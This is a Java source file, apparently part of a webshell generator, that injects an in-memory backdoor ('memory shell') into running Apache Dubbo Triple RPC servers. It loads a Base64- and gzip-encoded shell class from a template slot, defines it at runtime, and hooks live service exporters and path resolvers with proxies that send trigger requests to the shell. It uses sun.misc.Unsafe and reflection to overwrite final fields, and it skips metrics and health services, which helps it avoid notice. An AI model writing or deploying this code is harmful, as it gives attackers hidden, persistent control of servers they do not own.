package com.noone.javagen.injector;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.lang.reflect.Proxy;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Collection;
import java.util.Collections;
import java.util.IdentityHashMap;
import java.util.Iterator;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.zip.GZIPInputStream;

public class DubboTripleInjector extends ClassLoader implements InvocationHandler {

    private static final String COMPONENT_TYPE = "triple_service";
    private static final String INTERNAL_SERVICE = "java.util.concurrent.Callable";
    private static final String[] INTERNAL_SERVICE_PREFIXES = new String[]{
            "org.apache.dubbo.metadata.",
            "com.alibaba.dubbo.metadata.",
            "org.apache.dubbo.metrics.",
            "org.apache.dubbo.monitor.",
            "com.alibaba.dubbo.monitor.",
            "org.apache.dubbo.qos.",
            "org.apache.dubbo.springboot.",
            "io.grpc.health.",
            "io.grpc.reflection.",
            "grpc.health."
    };

    private static String msg = "";
    private static volatile Class<?> cachedInvocationType;
    private static volatile Method cachedAttachmentsMethod;
    private static volatile Method cachedArgumentsMethod;

    private Object shell;
    private Object delegateInvoker;
    private Object proxyObject;
    private Object resolverMapping;
    private Object resolverKey;
    private Object wrapperHolder;
    private Field wrapperField;

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public String getComponentType() {
        return COMPONENT_TYPE;
    }

    public Object getShellComponent() {
        return shell;
    }

    public Object getDelegateInvoker() {
        return delegateInvoker;
    }

    public boolean replaceDelegateInvoker(Object replacement) {
        delegateInvoker = replacement;
        return true;
    }

    public boolean restoreComponent() {
        shell = null;
        restoreResolverMapping();
        restoreWrappedInvoker();
        return true;
    }

    public DubboTripleInjector() {
        try {
            msg = inject() ? "[*] dubbo triple ready" : "[-] no active triple server/protocol found";
        } catch (Throwable t) {
            msg = "[-] dubbo triple inject failed: " + t.getClass().getName() + ": " + t.getMessage();
        }
    }

    private DubboTripleInjector(Object shell, Object delegateInvoker) {
        this.shell = shell;
        this.delegateInvoker = delegateInvoker;
    }

    public String toString() {
        return msg;
    }

    @Override
    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        String name = method.getName();
        if ("equals".equals(name) && args != null && args.length == 1) {
            return Boolean.valueOf(proxy == args[0]);
        }
        if ("hashCode".equals(name) && (args == null || args.length == 0)) {
            return Integer.valueOf(System.identityHashCode(proxy));
        }
        if ("toString".equals(name) && (args == null || args.length == 0)) {
            return "DubboTripleProxy[" + getClassName() + "]";
        }
        if ("invoke".equals(name) && args != null && args.length == 1) {
            Object invocation = args[0];
            if (shell == null) {
                if (delegateInvoker != null) {
                    return forwardInvoke(method, delegateInvoker, args);
                }
                return buildRpcResult(invocation, null);
            }
            try {
                Map<String, String> headers = extractHeaders(invocation);
                byte[] raw = extractRawPayload(invocation);
                if (raw != null) {
                    Object[] out = new Object[1];
                    if (shell.equals(new Object[]{"triple", headers, raw, out}) && out[0] != null) {
                        Object res = buildRpcResult(invocation, out[0]);
                        if (res != null) {
                            return res;
                        }
                    }
                }
            } catch (Throwable ignored) {
            }
            if (delegateInvoker != null) {
                return forwardInvoke(method, delegateInvoker, args);
            }
            return buildRpcResult(invocation, null);
        }
        if (delegateInvoker != null) {
            return forwardInvoke(method, delegateInvoker, args);
        }
        return null;
    }

    public boolean inject() throws Exception {
        ClassLoader cl = findTripleClassLoader();
        if (cl == null) {
            return false;
        }
        Object shellInstance = loadShell(cl);
        boolean injected = false;

        injected |= injectIntoTripleExporters(cl, shellInstance);
        injected |= registerPathResolverInvoker(cl, shellInstance);
        return injected;
    }

    private boolean injectIntoTripleExporters(ClassLoader cl, Object shellInstance) {
        boolean wrapped = false;
        try {
            Class<?> triCls = Class.forName("org.apache.dubbo.rpc.protocol.tri.TripleProtocol", false, cl);
            Class<?> protoIface = Class.forName("org.apache.dubbo.rpc.Protocol", false, cl);
            Class<?> invIface = Class.forName("org.apache.dubbo.rpc.Invoker", false, cl);

            List<Object> models = collectFrameworkModels(cl);
            for (int m = 0; m < models.size(); m++) {
                Object fw = models.get(m);
                try {
                    Object loader = fw.getClass().getMethod("getExtensionLoader", new Class[]{Class.class})
                            .invoke(fw, new Object[]{protoIface});
                    Object cached = getFieldValue(loader, "cachedInstances");
                    if (cached instanceof Map) {
                        Object holder = ((Map<?, ?>) cached).get("tri");
                        Object triProto = getFieldValue(holder, "value");
                        if (holder != null && triProto == null) {
                            triProto = holder;
                        }
                        if (triCls.isInstance(triProto)) {
                            wrapped |= wrapProtocol(triProto, invIface, cl, shellInstance);
                        }
                    }
                } catch (Throwable ignored) {
                }
            }
        } catch (Throwable ignored) {
        }
        return wrapped;
    }

    private boolean wrapProtocol(Object protocol, Class<?> invIface, ClassLoader cl, Object shellInstance) {
        boolean wrapped = false;
        Object exportersObj = getFieldValue(protocol, "exporterMap");
        if (!(exportersObj instanceof Map)) {
            return false;
        }
        Iterator<?> it = ((Map<?, ?>) exportersObj).values().iterator();
        while (it.hasNext()) {
            Object exporter = it.next();
            Field f = findField(exporter.getClass(), "invoker");
            if (f == null) continue;
            try {
                f.setAccessible(true);
                Object cur = f.get(exporter);
                if (cur == null) continue;
                if (isInternalTripleTarget(exporter, cur)) {
                    continue;
                }
                if (containsActiveComponent(cur)) {
                    wrapped = true;
                    continue;
                }
                DubboTripleInjector handler = new DubboTripleInjector(shellInstance, cur);
                Object proxy = Proxy.newProxyInstance(cl, new Class[]{invIface}, handler);
                handler.proxyObject = proxy;
                handler.wrapperHolder = exporter;
                handler.wrapperField = f;
                setFieldValue(exporter, f, proxy);
                wrapped = true;
            } catch (Throwable ignored) {
            }
        }
        return wrapped;
    }

    private static boolean isInternalTripleTarget(Object exporter, Object invoker) {
        if (isInternalServiceUrl(invokeOptional(invoker, "getUrl"))) {
            return true;
        }
        if (isInternalServiceUrl(invokeOptional(exporter, "getUrl"))) {
            return true;
        }
        Object interfaceType = invokeOptional(invoker, "getInterface");
        if (interfaceType instanceof Class
                && isInternalServiceName(((Class<?>) interfaceType).getName())) {
            return true;
        }
        interfaceType = invokeOptional(exporter, "getInterface");
        return interfaceType instanceof Class
                && isInternalServiceName(((Class<?>) interfaceType).getName());
    }

    private static boolean isInternalServiceUrl(Object url) {
        if (url == null) {
            return false;
        }
        if ("1".equals(stringValue(urlParameter(url, "nnep_bridge")))) {
            return true;
        }
        if (isInternalServiceName(stringValue(invokeOptional(url, "getServiceInterface")))) {
            return true;
        }
        if (isInternalServiceName(stringValue(urlParameter(url, "interface")))) {
            return true;
        }
        return isInternalServiceName(stringValue(invokeOptional(url, "getPath")));
    }

    private static Object urlParameter(Object url, String key) {
        try {
            Method method = url.getClass().getMethod("getParameter",
                    new Class[]{String.class});
            return method.invoke(url, new Object[]{key});
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static boolean isInternalServiceName(String serviceName) {
        if (serviceName == null || serviceName.length() == 0) {
            return false;
        }
        String normalized = serviceName.charAt(0) == '/'
                ? serviceName.substring(1) : serviceName;
        if (INTERNAL_SERVICE.equals(normalized)) {
            return true;
        }
        for (int i = 0; i < INTERNAL_SERVICE_PREFIXES.length; i++) {
            if (normalized.startsWith(INTERNAL_SERVICE_PREFIXES[i])) {
                return true;
            }
        }
        return false;
    }

    private static String stringValue(Object value) {
        return value == null ? "" : String.valueOf(value);
    }

    private boolean registerPathResolverInvoker(ClassLoader cl, Object shellInstance) {
        String[] resolverClassNames = new String[]{
                "org.apache.dubbo.rpc.PathResolver",
                "org.apache.dubbo.rpc.protocol.tri.PathResolver"
        };
        boolean registered = false;
        Class<?> invIface;
        try {
            invIface = Class.forName("org.apache.dubbo.rpc.Invoker", false, cl);
        } catch (Throwable ignored) {
            return false;
        }
        String path = normalizePath(getUrlPattern());
        if (isInternalServiceName(path)) {
            return false;
        }

        for (int r = 0; r < resolverClassNames.length; r++) {
            try {
                Class<?> resolverCls = Class.forName(resolverClassNames[r], false, cl);
                List<Object> models = collectFrameworkModels(cl);
                for (int m = 0; m < models.size(); m++) {
                    try {
                        Object loader = models.get(m).getClass()
                                .getMethod("getExtensionLoader", new Class[]{Class.class})
                                .invoke(models.get(m), new Object[]{resolverCls});
                        Object resolver = loader.getClass().getMethod("getDefaultExtension", new Class[0])
                                .invoke(loader, new Object[0]);
                        if (resolver != null && addPathResolver(resolver, invIface, cl, shellInstance, path)) {
                            registered = true;
                        }
                    } catch (Throwable ignored) {
                    }
                }
                if (!registered) {
                    Class<?> loaderCls = Class.forName("org.apache.dubbo.common.extension.ExtensionLoader", false, cl);
                    Object loader = loaderCls.getMethod("getExtensionLoader", new Class[]{Class.class})
                            .invoke(null, new Object[]{resolverCls});
                    Object resolver = loader.getClass().getMethod("getDefaultExtension", new Class[0])
                            .invoke(loader, new Object[0]);
                    if (resolver != null && addPathResolver(resolver, invIface, cl, shellInstance, path)) {
                        registered = true;
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        return registered;
    }

    private boolean addPathResolver(Object resolver, Class<?> invIface, ClassLoader cl,
                                    Object shellInstance, String path) {
        try {
            Map mapping = pathResolverMap(resolver);
            Object existing = mapping == null ? null : mapping.get(path);
            if (existing != null && containsActiveComponent(existing)) {
                return true;
            }
            DubboTripleInjector handler = new DubboTripleInjector(shellInstance, existing);
            Object proxy = Proxy.newProxyInstance(cl, new Class[]{invIface}, handler);
            handler.proxyObject = proxy;
            handler.resolverMapping = mapping;
            handler.resolverKey = path;
            Method addMethod = resolver.getClass().getMethod("add", new Class[]{String.class, invIface});
            addMethod.invoke(resolver, new Object[]{path, proxy});
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private static List<Object> collectFrameworkModels(ClassLoader cl) {
        List<Object> models = new ArrayList<Object>();
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        try {
            Class<?> fwCls = Class.forName("org.apache.dubbo.rpc.model.FrameworkModel", false, cl);
            Object fwList = fwCls.getMethod("getAllInstances", new Class[0]).invoke(null, new Object[0]);
            if (fwList instanceof Collection) {
                Iterator<?> it = ((Collection<?>) fwList).iterator();
                while (it.hasNext()) {
                    collectScopeTree(it.next(), models, seen);
                }
            }
            Class<?> appCls = Class.forName("org.apache.dubbo.rpc.model.ApplicationModel", false, cl);
            Object app = appCls.getMethod("defaultModel", new Class[0]).invoke(null, new Object[0]);
            collectScopeTree(app, models, seen);
        } catch (Throwable ignored) {
        }
        return models;
    }

    private static void collectScopeTree(Object scope, List<Object> models, Set<Object> seen) {
        if (scope == null || !seen.add(scope)) return;
        models.add(scope);
        collectNestedScopes(invokeOptional(scope, "getAllApplicationModels"), models, seen);
        collectNestedScopes(invokeOptional(scope, "getApplicationModels"), models, seen);
        collectNestedScopes(invokeOptional(scope, "getModuleModels"), models, seen);
        collectScopeTree(invokeOptional(scope, "getDefaultModule"), models, seen);
        collectScopeTree(invokeOptional(scope, "getInternalModule"), models, seen);
        collectScopeTree(invokeOptional(scope, "getInternalApplicationModel"), models, seen);
    }

    private static void collectNestedScopes(Object scopes, List<Object> models, Set<Object> seen) {
        if (!(scopes instanceof Collection)) return;
        Iterator<?> it = ((Collection<?>) scopes).iterator();
        while (it.hasNext()) {
            collectScopeTree(it.next(), models, seen);
        }
    }

    private static Object invokeOptional(Object target, String name) {
        if (target == null) return null;
        try {
            return target.getClass().getMethod(name, new Class[0]).invoke(target, new Object[0]);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static String normalizePath(String p) {
        if (p == null || p.length() == 0 || "/*".equals(p) || "{{urlPattern}}".equals(p)) {
            return "/noone.TripleService";
        }
        return p.startsWith("/") ? p : ("/" + p);
    }

    private static Method invocationMethod(Class<?> type, boolean arguments) {
        if (cachedInvocationType == type) {
            return arguments ? cachedArgumentsMethod : cachedAttachmentsMethod;
        }
        synchronized (DubboTripleInjector.class) {
            if (cachedInvocationType != type) {
                cachedAttachmentsMethod = resolveMethod(type, "getObjectAttachments");
                cachedArgumentsMethod = resolveMethod(type, "getArguments");
                cachedInvocationType = type;
            }
        }
        return arguments ? cachedArgumentsMethod : cachedAttachmentsMethod;
    }

    private static Method resolveMethod(Class<?> type, String name) {
        try {
            return type.getMethod(name, new Class[0]);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static Map<String, String> extractHeaders(Object invocation) {
        Map<String, String> headers = new LinkedHashMap<String, String>();
        if (invocation == null) return headers;
        try {
            Method m = invocationMethod(invocation.getClass(), false);
            if (m == null) return headers;
            Object obj = m.invoke(invocation, new Object[0]);
            if (obj instanceof Map) {
                Iterator<?> it = ((Map<?, ?>) obj).entrySet().iterator();
                while (it.hasNext()) {
                    Map.Entry<?, ?> e = (Map.Entry<?, ?>) it.next();
                    Object value = e.getValue();
                    if (e.getKey() != null
                            && (value instanceof CharSequence || value instanceof Number || value instanceof Boolean)) {
                        headers.put(String.valueOf(e.getKey()), String.valueOf(value));
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        return headers;
    }

    private static byte[] extractRawPayload(Object invocation) {
        if (invocation == null) return null;
        try {
            Method m = invocationMethod(invocation.getClass(), true);
            if (m == null) return null;
            Object obj = m.invoke(invocation, new Object[0]);
            if (obj instanceof Object[]) {
                Object[] args = (Object[]) obj;
                for (int i = 0; i < args.length; i++) {
                    if (args[i] instanceof byte[]) {
                        return (byte[]) args[i];
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        return null;
    }

    private void restoreResolverMapping() {
        if (!(resolverMapping instanceof Map) || resolverKey == null || proxyObject == null) {
            resolverMapping = null;
            resolverKey = null;
            return;
        }
        Map mapping = (Map) resolverMapping;
        if (mapping.get(resolverKey) == proxyObject) {
            if (delegateInvoker == null) {
                mapping.remove(resolverKey);
            } else {
                mapping.put(resolverKey, delegateInvoker);
            }
        }
        resolverMapping = null;
        resolverKey = null;
        proxyObject = null;
    }

    private void restoreWrappedInvoker() {
        if (wrapperHolder == null || wrapperField == null || proxyObject == null) {
            wrapperHolder = null;
            wrapperField = null;
            return;
        }
        try {
            wrapperField.setAccessible(true);
            if (wrapperField.get(wrapperHolder) == proxyObject) {
                setFieldValue(wrapperHolder, wrapperField, delegateInvoker);
            }
        } catch (Throwable ignored) {
        }
        wrapperHolder = null;
        wrapperField = null;
        proxyObject = null;
    }

    private boolean containsActiveComponent(Object value) {
        Object current = value;
        Set<Object> seen = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        int depth = 0;
        while (current != null && seen.add(current) && depth++ < 64) {
            if (!Proxy.isProxyClass(current.getClass())) {
                current = nextInvoker(current);
                continue;
            }
            InvocationHandler handler = Proxy.getInvocationHandler(current);
            Object activeShell = invokeOptional(handler, "getShellComponent");
            if (activeShell == null) {
                activeShell = getFieldValue(handler, "shell");
            }
            if (activeShell != null && getClassName().equals(activeShell.getClass().getName())) {
                return true;
            }
            Object next = invokeOptional(handler, "getDelegateInvoker");
            if (next == null) {
                next = getFieldValue(handler, "delegateInvoker");
            }
            current = next == current ? null : next;
        }
        return false;
    }

    private static Object nextInvoker(Object value) {
        String[] names = new String[]{"nextNode", "val$next", "next", "invoker", "delegateInvoker"};
        for (int i = 0; i < names.length; i++) {
            Object next = getFieldValue(value, names[i]);
            if (next != null) {
                return next;
            }
        }
        return null;
    }

    private static Map pathResolverMap(Object resolver) {
        Object mapping = getFieldValue(resolver, "mapping");
        if (mapping instanceof Map) {
            return (Map) mapping;
        }
        mapping = getFieldValue(resolver, "path2Invoker");
        return mapping instanceof Map ? (Map) mapping : null;
    }

    private static Object buildRpcResult(Object invocation, Object value) {
        ClassLoader cl = invocation.getClass().getClassLoader();
        try {
            Class<?> asyncCls = Class.forName("org.apache.dubbo.rpc.AsyncRpcResult", false, cl);
            Class<?> invCls = Class.forName("org.apache.dubbo.rpc.Invocation", false, cl);
            Method factory = asyncCls.getMethod("newDefaultAsyncResult", new Class[]{Object.class, invCls});
            return factory.invoke(null, new Object[]{value, invocation});
        } catch (Throwable ignored) {
        }
        try {
            Class<?> appCls = Class.forName("org.apache.dubbo.rpc.AppResponse", false, cl);
            return appCls.getConstructor(new Class[]{Object.class}).newInstance(new Object[]{value});
        } catch (Throwable ignored) {
        }
        return null;
    }

    private ClassLoader findTripleClassLoader() {
        ClassLoader ctx = Thread.currentThread().getContextClassLoader();
        if (hasTripleClasses(ctx)) return ctx;
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread t : threads) {
            if (t == null) continue;
            if (hasTripleClasses(t.getContextClassLoader())) return t.getContextClassLoader();
            if (hasTripleClasses(t.getClass().getClassLoader())) return t.getClass().getClassLoader();
        }
        if (hasTripleClasses(getClass().getClassLoader())) return getClass().getClassLoader();
        return null;
    }

    private static boolean hasTripleClasses(ClassLoader cl) {
        if (cl == null) return false;
        try {
            Class.forName("org.apache.dubbo.rpc.protocol.tri.TripleProtocol", false, cl);
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private Object loadShell(ClassLoader cl) throws Exception {
        Class<?> clazz;
        try {
            clazz = cl.loadClass(getClassName());
        } catch (Throwable ignored) {
            byte[] raw = gzipDecompress(Base64.getDecoder().decode(getBase64String()));
            clazz = defineClass(getClassName(), raw, 0, raw.length);
        }
        return clazz.newInstance();
    }
    private static Exception asException(Throwable error) {
        return error instanceof Exception ? (Exception) error : new RuntimeException(error);
    }

    private static Object forwardInvoke(Method method, Object target, Object[] args) throws Throwable {
        try {
            return method.invoke(target, args);
        } catch (InvocationTargetException e) {
            throw e.getTargetException();
        }
    }

    private static Field findField(Class<?> cls, String name) {
        while (cls != null && cls != Object.class) {
            try {
                return cls.getDeclaredField(name);
            } catch (NoSuchFieldException ignored) {
                cls = cls.getSuperclass();
            }
        }
        return null;
    }

    private static Object getFieldValue(Object target, String name) {
        if (target == null) return null;
        Field f = findField(target.getClass(), name);
        if (f == null) return null;
        try {
            f.setAccessible(true);
            return f.get(target);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static void setFieldValue(Object target, Field f, Object val) throws Exception {
        try {
            f.setAccessible(true);
            if (Modifier.isFinal(f.getModifiers())) {
                try {
                    Field mod = Field.class.getDeclaredField("modifiers");
                    mod.setAccessible(true);
                    mod.setInt(f, f.getModifiers() & ~Modifier.FINAL);
                } catch (Throwable ignored) {
                }
            }
            f.set(target, val);
            return;
        } catch (Throwable ignored) {
        }
        Class<?> unsafeType = Class.forName("sun.misc.Unsafe");
        Field theUnsafe = unsafeType.getDeclaredField("theUnsafe");
        theUnsafe.setAccessible(true);
        Object unsafe = theUnsafe.get(null);
        Object base = target;
        long offset;
        if (Modifier.isStatic(f.getModifiers())) {
            base = unsafeType.getMethod("staticFieldBase", new Class[]{Field.class}).invoke(unsafe, new Object[]{f});
            offset = ((Long) unsafeType.getMethod("staticFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{f})).longValue();
        } else {
            offset = ((Long) unsafeType.getMethod("objectFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{f})).longValue();
        }
        unsafeType.getMethod("putObject", new Class[]{Object.class, Long.TYPE, Object.class})
                .invoke(unsafe, new Object[]{base, Long.valueOf(offset), val});
    }

    private static byte[] gzipDecompress(byte[] data) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzip = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            byte[] buf = new byte[4096];
            int n;
            while ((n = gzip.read(buf)) >= 0) {
                out.write(buf, 0, n);
            }
        } finally {
            gzip.close();
        }
        return out.toByteArray();
    }
}
